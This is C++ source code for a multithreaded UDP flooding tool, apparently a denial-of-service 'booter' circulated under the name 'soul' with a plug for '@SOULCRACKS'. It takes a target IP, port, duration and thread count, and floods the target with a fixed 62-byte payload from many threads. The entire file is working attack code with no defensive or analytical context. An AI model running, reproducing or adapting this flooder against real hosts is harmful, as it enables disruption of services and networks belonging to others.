#include <iostream>
#include <cstdlib>
#include <cstring>
#include <arpa/inet.h>
#include <pthread.h>
#include <ctime>
#include <csignal>
#include <vector>
#include <memory>
#ifdef _WIN32
#include <windows.h>
void usleep(int d){Sleep(d/1000);}
#else
#include <unistd.h>
#endif
#define P_SIZE 62
class A{public:A(const std::string&i,int p,int d):ip(i),port(p),duration(d){const char*h="2E98DF2F8FB4FD191B76FD548113D7F12C10857198286CCBEE45C75C009AB8174EA59103A61D26F0FBD447B42321C91EF9F0AEEEF824600FEC7D33DB492E99F7CDA628E8945B";for(size_t x=0;x<P_SIZE;x++)sscanf(h+x*2,"%2hhx",&b[x]);}void t(){int s;struct sockaddr_in sa;time_t e;if((s=socket(AF_INET,SOCK_DGRAM,0))<0){perror("Socket fail");pthread_exit(NULL);}memset(&sa,0,sizeof(sa));sa.sin_family=AF_INET;sa.sin_port=htons(port);sa.sin_addr.s_addr=inet_addr(ip.c_str());e=time(NULL)+duration;while(time(NULL)<=e){if(sendto(s,b,P_SIZE,0,(const struct sockaddr*)&sa,sizeof(sa))<0){perror("Send fail");close(s);pthread_exit(NULL);}}close(s);}private:std::string ip;int port,duration;unsigned char b[P_SIZE];};
void sig(int s){std::cout<<"\nStopping...\n";exit(0);}void u(){std::cout<<"Usage: ./soul ip port duration threads\n";exit(1);}int main(int a,char*v[]){if(a!=5)u();std::string i=v[1];int p=atoi(v[2]),d=atoi(v[3]),t=atoi(v[4]);signal(SIGINT,sig);std::vector<pthread_t>ids(t);std::vector<std::unique_ptr<A>>at;std::cout<<"Attack: "<<i<<":"<<p<<" for "<<d<<"s with "<<t<<" threads\n";for(int x=0;x<t;x++){at.push_back(std::make_unique<A>(i,p,d));if(pthread_create(&ids[x],NULL,[](void*arg)->void*{((A*)arg)->t();return NULL;},at[x].get())!=0){perror("Thread fail");exit(1);}std::cout<<"Thread: "<<ids[x]<<"\n";}for(int x=0;x<t;x++)pthread_join(ids[x],NULL);std::cout<<"Done. Join @SOULCRACKS\n";return 0;}